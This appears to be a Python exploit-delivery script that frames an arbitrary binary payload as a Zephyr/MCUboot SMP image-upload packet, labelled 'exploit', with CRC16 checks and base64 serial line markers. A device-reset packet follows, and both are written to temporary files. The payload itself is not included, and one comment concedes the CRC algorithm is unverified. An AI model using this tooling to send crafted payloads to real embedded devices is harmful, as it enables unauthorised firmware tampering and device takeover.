import base64, struct, json

def crc16_itu(data, crc=0):
    # same algorithm as Zephyr crc16_itu_t (poly 0x1021 reflected? verify against stock)
    for b in data:
        crc = (((crc & 0xff) << 8) | ((crc >> 8) & 0xff)) ^ b
        crc = ((crc & 0xff) >> 4) ^ crc
        crc = crc ^ ((crc & 0xf) << 12)
        crc = ((crc & 0xff) << 5) ^ crc
        crc &= 0xffff
    return crc

def build_packet(op, group, cmd, payload, seq=0):
    smp = struct.pack('>BBHHBB', op, 0, len(payload), group, seq, cmd) + payload
    body = smp + struct.pack('>H', crc16_itu(smp))
    return struct.pack('>H', len(body)) + body

def lines_for(pkt, marker0=b'\x06\x09', marker1=b'\x04\x14', maxb64=124):
    b64 = base64.b64encode(pkt)
    out=[]
    for i in range(0,len(b64),maxb64):
        ch=b64[i:i+maxb64]
        out.append((marker0 if i==0 else marker1) + ch + b'\n')
    return out

payload=open('/private/tmp/vi_payload207.bin','rb').read()
exploit=build_packet(2,1,1,payload,seq=0)
el=lines_for(exploit)
reset=build_packet(2,0,5,b'\xa0',seq=0xa5)
rl=lines_for(reset)
# also test with no payload reset maybe
open('/private/tmp/vi_exploit_pkt.bin','wb').write(exploit)
open('/private/tmp/vi_reset_pkt.bin','wb').write(reset)
with open('/private/tmp/vi_exploit_lines.json','w') as f: json.dump([x.hex() for x in el],f)
with open('/private/tmp/vi_reset_lines.json','w') as f: json.dump([x.hex() for x in rl],f)
print('exploit pkt',len(exploit),exploit[:12].hex(),'lines',[(len(x),len(x)-3) for x in el])
print('reset pkt',len(reset),reset.hex(),'lines',[(len(x),len(x)-3) for x in rl])
# verify CRC over smp+crc ==0 as stock checks
for name,pkt in [('exploit',exploit),('reset',reset)]:
    body=pkt[2:]
    print(name,'crc_check',hex(crc16_itu(body)), 'lenfield',struct.unpack('>H',pkt[:2])[0],len(body))
